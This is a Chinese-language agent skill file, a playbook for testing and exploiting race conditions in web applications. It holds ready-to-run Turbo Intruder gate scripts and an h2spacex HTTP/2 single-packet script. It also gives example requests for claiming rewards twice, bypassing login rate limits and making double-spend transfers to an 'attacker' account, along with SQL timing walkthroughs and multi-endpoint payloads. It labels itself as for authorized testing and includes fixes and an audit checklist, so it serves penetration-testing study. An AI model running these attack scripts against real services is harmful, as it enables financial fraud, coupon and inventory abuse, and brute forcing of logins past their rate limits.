---
name: race-condition
description: >-
  竞态条件——一次性操作、并发 HTTP 滥用、限流绕过、Turbo Intruder gate、HTTP/2 单包攻击、CWE-362 型同步缺口时用。
category: web
layer: technique
tags: [technique, web, race, condition]
---

# 技能：竞态条件 —— 测试与利用剧本

> **AI 加载指令**：竞态条件视为**授权/状态完整性**问题：非原子"先读后写"使并发请求观察过期状态，优先**一次性**/**余额类**操作。将**并行传输**（HTTP/1.1 末字节、HTTP/2 单包、Turbo Intruder 闸门）与**应用层证据**（重复成功响应、不一致余额、重复账本行）结合。**仅限授权测试。** 路由：业务工作流/优惠券/库存/一次性奖励从本技能开始，交叉加载 `business-logic-vulnerabilities`。

## 0. 快速开始 —— 优先测试什么

目标端点：**检查**与**更新**不太可能是单个原子数据库操作的地方：

| 优先级 | 操作类别 | 示例路径 / 参数 |
|---|---|---|
| 1 | 一次性兑换 / 优惠券 / 奖励 | `redeem`, `apply_coupon`, `claim_reward`, `voucher` |
| 2 | 余额 / 配额 / 库存扣减 | `transfer`, `purchase`, `reserve`, `inventory` |
| 3 | 邀请 / 推荐 / 注册奖励 | `invite_accept`, `referral_claim` |
| 4 | 密码 / 邮箱 / MFA 验证 | `verify_token`, `confirm_email`, `reset_password` |
| 5 | 无强键的看似幂等的 API | 每用户本应只成功一次的 `POST` |

1. 在代理中捕获**状态变更**请求。
2. 将**20–100** 个副本**在工具允许的范围内尽可能同时**发送。
3. 对结果分类：预期的 **0/1 次成功** 对比 **N 次成功** 或 **不一致的最终状态**。

## 1. 核心概念

**TOCTOU**：决策（检查）与变更（使用）并非一个不可分割的步骤 —— 线程 A、B 都 CHECK 看到"正常"，再各自 USE/UPDATE → 重复效果。

非原子"先读后写"：`balance = SELECT balance FROM accounts WHERE id = ?` → `if balance >= amount` → `UPDATE accounts SET balance = balance - ? WHERE id = ?`；两个并发请求都可能在任一 `UPDATE` 提交前通过 `if` 检查。

| 层级 | 出问题之处 |
|---|---|
| **应用层** | 内存标志、缓存或会话显示"尚未使用"，而数据库已更新 —— 或相反。 |
| **ORM / 服务层** | 两个实例，无分布式锁；各自都认为自己拥有决策权。 |
| **数据库层** | 缺少 `SELECT … FOR UPDATE`、隔离级别错误，或逻辑跨多条语句拆分且无事务。 |
| **API 网关层** | 每 IP 限流是**先检查后递增** —— 并行突发通过了重复检查。 |

`UNIQUE` 约束和**幂等键**通常能消除整类 bug —— 测试应用是否在热路径上**强制**执行它们。

## 2. 攻击模式

### 2.1 限额超额（重复兑换 / 重复领取）
并行多次发送**相同的**已认证请求：
```http
POST /api/v1/rewards/claim HTTP/1.1
Host: target.example
Authorization: Bearer <token>
Content-Type: application/json

{"reward_id":"welcome_bonus"}
```
**成功信号**：HTTP `200`/`201` 出现多次、账本条目重复，或余额高于策略允许值。

### 2.2 通过并发绕过速率限制
限流实现为**逐请求检查计数器**但没有原子递增时：
```http
POST /api/v1/login HTTP/1.1
Host: target.example
Content-Type: application/json

{"email":"victim@example.com","password":"wrong"}
```
一波内 **N** 个并行尝试 vs **N** 个串行尝试。**成功信号**：被接受的失败次数超过文档规定的上限，或当突发在单个窗口内完成时锁定从未触发。

### 2.3 多步骤利用（抢在流水线之前）
工作流 `create → pay → confirm`；若 **confirm** 没有以密码学方式绑定到 **pay** 的完成状态：① 从同一会话/商品启动两条并行流水线；② 通道 A 的 **pay** 进行中/被放弃时完成通道 B 的 **confirm**。**成功信号**：商品在无匹配支付下被标记已支付/已发货，或状态向后跳跃。

## 3. HTTP/1.1 末字节同步

让所有请求**阻塞**在每个套接字已发送完整请求、**仅差 body 最后一个字节**处（`Client N: [headers + body - 1 byte] → hold → flush last byte together`），再同时释放以紧凑成簇。工具：自定义脚本、Burp 扩展，或 **Turbo Intruder** `gate` 模式（见 §5）。

## 4. HTTP/2 单包攻击

复用多个完整 HTTP/2 流并**合并**帧，使所有请求首批字节在**一个** TCP 段内离开网卡，接收端以**亚毫秒**间隔处理（`[Req A/B/C stream] --HTTP/2--> one burst --> app worker pool`）。

Burp Repeater：1. 打开多个标签页或选择多个请求；2. 用 **Send group (parallel)** / **single-packet attack**；3. 如目标支持优先 HTTP/2。

## 5. TURBO INTRUDER 模板

仓库：[PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder)。设置 `concurrentConnections=30`、`requestsPerConnection=30`，用**闸门**让所有线程同时触发。核心模式：`for _ in range(N): engine.queue(request, gate="race1"); engine.openGate("race1")`。

### 5.1 模板 1 —— 同一端点，闸门释放
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30,
        requestsPerConnection=30, pipeline=False, engine=Engine.THREADED,
        maxRetriesPerRequest=0)
    for i in range(30):
        engine.queue(target.req, gate="race1")
    engine.openGate("race1")

def handleResponse(req, interesting):
    table.add(req)
```

**Header 要求**（每副本唯一便于日志关联）：
```http
x-request: %s
```
字典配对时 Turbo Intruder 替换 `%s`；发送前保留在 Repeater **基础请求**中。

### 5.2 模板 2 —— 多端点，同一闸门
对 **target-1** 的一次 **POST**（状态变更）加对 **target-2** 的**多次 GET**（读取侧），一起释放扩大 TOCTOU 观察面：
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30,
        requestsPerConnection=30, pipeline=False, engine=Engine.THREADED,
        maxRetriesPerRequest=0)
    engine.queue(post_to_target1, gate="race1")
    for _ in range(30):
        engine.queue(get_target2, gate="race1")
    engine.openGate("race1")
```
端点不同时可复制 `RequestEngine` 实例调整主机/路径（Turbo Intruder 支持多个引擎，查阅上游文档）。

## 6. CVE 参考 —— CVE-2022-4037

**CVE-2022-4037**（GitLab CE/EE）：竞态条件导致**已验证邮箱地址伪造**，并在产品充当 **OAuth 身份提供方**时带来风险 —— 涉及第三方账号关联/影响场景。**CWE-362**。公开研究已用 **HTTP/2 单包**风格时序演示如何赢得狭窄窗口。邮箱验证、OAuth 关联、"确认所有权"流程是高价值竞态目标。

参考：
- [NVD — CVE-2022-4037](https://nvd.nist.gov/vuln/detail/CVE-2022-4037)
- GitLab 安全公告和厂商 CVE JSON，以获取受影响的版本范围

## 7. 工具

| 工具 | 作用 |
|---|---|
| [PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder) | 高并发重放、**闸门**、在 Burp 中编写脚本。 |
| [JavanXD/Raceocat](https://github.com/JavanXD/Raceocat) | 面向竞态的 HTTP 客户端模式（验证与你的技术栈的兼容性）。 |
| [nxenon/h2spacex](https://github.com/nxenon/h2spacex) | HTTP/2 底层 / 单包风格实验（仅限授权目标）。 |
| **Burp Suite — Repeater** | **Send group (parallel)** / **single-packet attack**，用于多请求同步。 |

## 8. 证据清单与判据

判据：
- 状态变更 API？否 → 停止；是 → 一次性/余额/验证？
- 优惠券类 → 并行相同请求 → 重复成功？→ 报告+证据；否则 HTTP/2 单包攻击（Burp group / h2spacex）
- 速率限制 → 并行 vs 串行 → 超出限制？→ 报告+证据；否则 TI 闸门（TI gates / Raceocat）
- 多步骤 → 并行流水线 → 状态不一致？→ 报告+证据；否则深入逐步分析（TI + trace IDs）

**如何确认（证据清单）**：
1. 并行下的**可复现的**重复成功，而非偶发的单次重试。
2. **服务端**产物：两行记录、两封邮件、两次授权，或错误的最终余额。
3. 在日志中用 `x-request`（或类似）标记或唯一的 body 字段进行**关联**（授权环境）。

**路由总结**：如果场景更多是关于业务规则、定价或工作流绕过，加载 `skills/business-logic-vulnerabilities/SKILL.md`；本文件聚焦于**并发与传输层同步**。

## 9. HTTP/2 单包攻击 —— 详细机制

Nagle（RFC 896）合并 HEADERS+DATA 帧为单个 TCP 段（`[Stream 1/3/5 H+D] → TCP segment`）；`TCP_NODELAY` 禁用时自然合并，否则用 `writev()`。**每 MSS 约 20–30 个小请求**，超过则跨包降低同步性。服务端 `NIC IRQ → recv() → demuxer → dispatch` 扇出工作线程池（`Stream 1/3/5 → worker A/B/C`），分发间隔 **< 100 μs**（HTTP/1.1 末字节 1–5 ms）。

| 因素 | HTTP/2 单包 | HTTP/1.1 末字节 |
|---|---|---|
| 所需连接数 | 1 | N（每请求一个） |
| 线路同步 | 同一 TCP 段 | N 个段"同时"释放 |
| 网络抖动影响 | 零（同一包） | 每个连接有独立 RTT |
| 服务端分发间隔 | < 100 μs | 典型 1–5 ms |
| 实际限制 | 每 MTU 约 20–30 个请求 | 受连接建立限制 |

h2spacex 实际执行：
```python
import h2spacex
h2_conn = h2spacex.H2OnTCPSocket(hostname="target.example.com", port_number=443)
headers_list = []
for i in range(20):
    headers_list.append([(":method", "POST"), (":path", "/api/v1/rewards/claim"),
        (":authority", "target.example.com"), (":scheme", "https"),
        ("content-type", "application/json"), ("authorization", "Bearer TOKEN")])
h2_conn.setup_connection()
h2_conn.send_ping_frame()
h2_conn.send_multiple_requests_at_once(
    headers_list, body_list=[b'{"reward_id":"welcome_bonus"}'] * 20)
responses = h2_conn.read_multiple_responses()
```

## 10. 数据库隔离级别利用矩阵

| 隔离级别 | 利用的现象 | 攻击窗口 | 典型易受攻击模式 |
|---|---|---|---|
| **READ UNCOMMITTED** | 脏读 | 线程 B 读取线程 A 未提交的写入 | `SELECT balance` 看到进行中的扣减，按过期逻辑继续 |
| **READ COMMITTED** | 不可重复读（TOCTOU） | 两线程都读取已提交的余额，都通过检查，都扣减 | `SELECT` → 应用检查 → `UPDATE`，无 `FOR UPDATE` |
| **REPEATABLE READ** | 幻读 | 快照隔离隐藏并发插入；两线程都看到"0 次领取"并插入 | 无 UNIQUE 约束的 `INSERT IF NOT EXISTS` 模式 |
| **SERIALIZABLE** | 咨询锁绕过 | 应用使用 `pg_advisory_lock()` / `GET_LOCK()`，但作用域错误或键可推导 | 锁键来自用户输入；会话级与事务级作用域不匹配 |

READ COMMITTED TOCTOU（生产中最常见）：
```sql
SELECT balance FROM accounts WHERE id=1;  -- A returns 100
SELECT balance FROM accounts WHERE id=1;  -- B returns 100
-- app: 100 >= 100 ✓ (both)
UPDATE accounts SET balance = balance - 100 WHERE id=1;  -- A
UPDATE accounts SET balance = balance - 100 WHERE id=1;  -- B
COMMIT; -- A balance = 0
COMMIT; -- B balance = -100 ← 双重支付
```
**修复验证**：`SELECT ... FOR UPDATE` 应阻塞线程 B 的 SELECT，直到线程 A 提交。

REPEATABLE READ 幻影插入：
```sql
SELECT count(*) FROM claims WHERE user_id=1 AND coupon='X';  -- A snapshot T0 → 0
SELECT count(*) FROM claims WHERE user_id=1 AND coupon='X';  -- B snapshot T0 → 0
INSERT INTO claims ...;  -- A
INSERT INTO claims ...;  -- B
COMMIT; -- succeeds
COMMIT; -- succeeds ← 重复领取
```
**修复**：`UNIQUE(user_id, coupon_id)` 约束会使其中一个 INSERT 因重复键错误而失败，无论隔离级别如何。

SERIALIZABLE 咨询锁绕过：
```sql
SELECT pg_advisory_lock(hashtext('coupon_' || $coupon_id));
-- 绕过向量：1. 锁是会话级作用域但事务回滚 → 锁持续存在，下一个事务跳过
-- 2. 另一条代码路径在未获取锁的情况下到达领取逻辑
-- 3. 攻击者通过缺少锁的替代 API 端点触发领取
```

快速审计清单：
```text
□ SHOW TRANSACTION ISOLATION LEVEL — 数据库运行在什么级别？
□ 热路径是否使用 SELECT ... FOR UPDATE 或显式行锁？
□ check-then-act 序列是否在单个事务内？
□ 关键状态表是否强制了 UNIQUE 约束？
□ 多实例部署：是否有分布式锁（Redis SETNX / Zookeeper）？
```

## 11. 限额超额攻击模式

| # | 目标 | 预期 / 状态 | 攻击 | 证据（判据） |
|---|---|---|---|---|
| 11.1 优惠券 / 促销码 | `POST /api/apply-coupon {"code":"SUMMER50"}` | 每用户一次 | 20 个并行相同请求 | 多个 200 响应，最终订单总额 = 应用了 N × 折扣 |
| 11.2 投票 / 评分 | `POST /api/vote {"post_id":123,"direction":"up"}` | 每用户每帖一票 | 50 个并行投票请求 | 票数 += N，或数据库显示同一用户+帖子有多行投票 |
| 11.3 余额双重支付 | `POST /api/transfer {"to":"attacker","amount":100}` | 余额恰好 100 | 2 个及以上并行转账 | 两者都成功，发送方余额变为负数，接收方收到 200 |
| 11.4 库存超卖 | `POST /api/purchase {"item_id":"limited_edition","qty":1}` | 剩余 1 件 | 20 个并行购买请求 | 创建了多个订单，库存计数器变为负数 |
| 11.5 推荐 / 注册奖励 | `POST /api/referral/claim {"code":"REF_ABC"}` | 每个被推荐用户一次领取 | 来自同一会话的并行领取 | 奖励多次记入推荐人账户 |

变体：apply-coupon 与 checkout 并行；外部系统提现（加密货币、银行电汇）撤销困难。

## 12. 单包多端点攻击

一次 HTTP/2 单包突发中向**不同端点**发送请求，同时命中检查与变更路径以扩大 TOCTOU 窗口。单个 TCP 段：
- 模式 1 状态检查+变更：`Stream 1 GET /api/balance`（探测前）；`Stream 3/5 POST /api/transfer`（变更/重复）；`Stream 7 GET /api/balance`（探测后）→ 余额不一致证实命中竞态窗口。
- 模式 2 跨资源：`Stream 1 POST /api/coupon/apply`；`Stream 3 POST /api/order/checkout` → 折扣可能在结账锁定价格之后才生效。
- 模式 3 认证+特权：`Stream 1 POST /api/email/verify?token=TOKEN`；`Stream 3 POST /api/account/upgrade`（需已验证邮箱）→ 验证未提交的短暂窗口内升级可能成功。

实践：Burp Repeater 将 targeting **不同路径**的请求加到同一组 → "Send group (single packet)"。
```python
headers_balance = [(":method", "GET"), (":path", "/api/balance"), ...]
headers_transfer = [(":method", "POST"), (":path", "/api/transfer"), ...]
all_headers = [headers_balance] + [headers_transfer] * 5 + [headers_balance]
all_bodies = [b""] + [b'{"to":"attacker","amount":100}'] * 5 + [b""]
h2_conn.send_multiple_requests_at_once(all_headers, body_list=all_bodies)
```

## 相关

- **business-logic-vulnerabilities** —— 工作流、优惠券滥用和逻辑优先的检查清单（`../business-logic-vulnerabilities/SKILL.md`）。
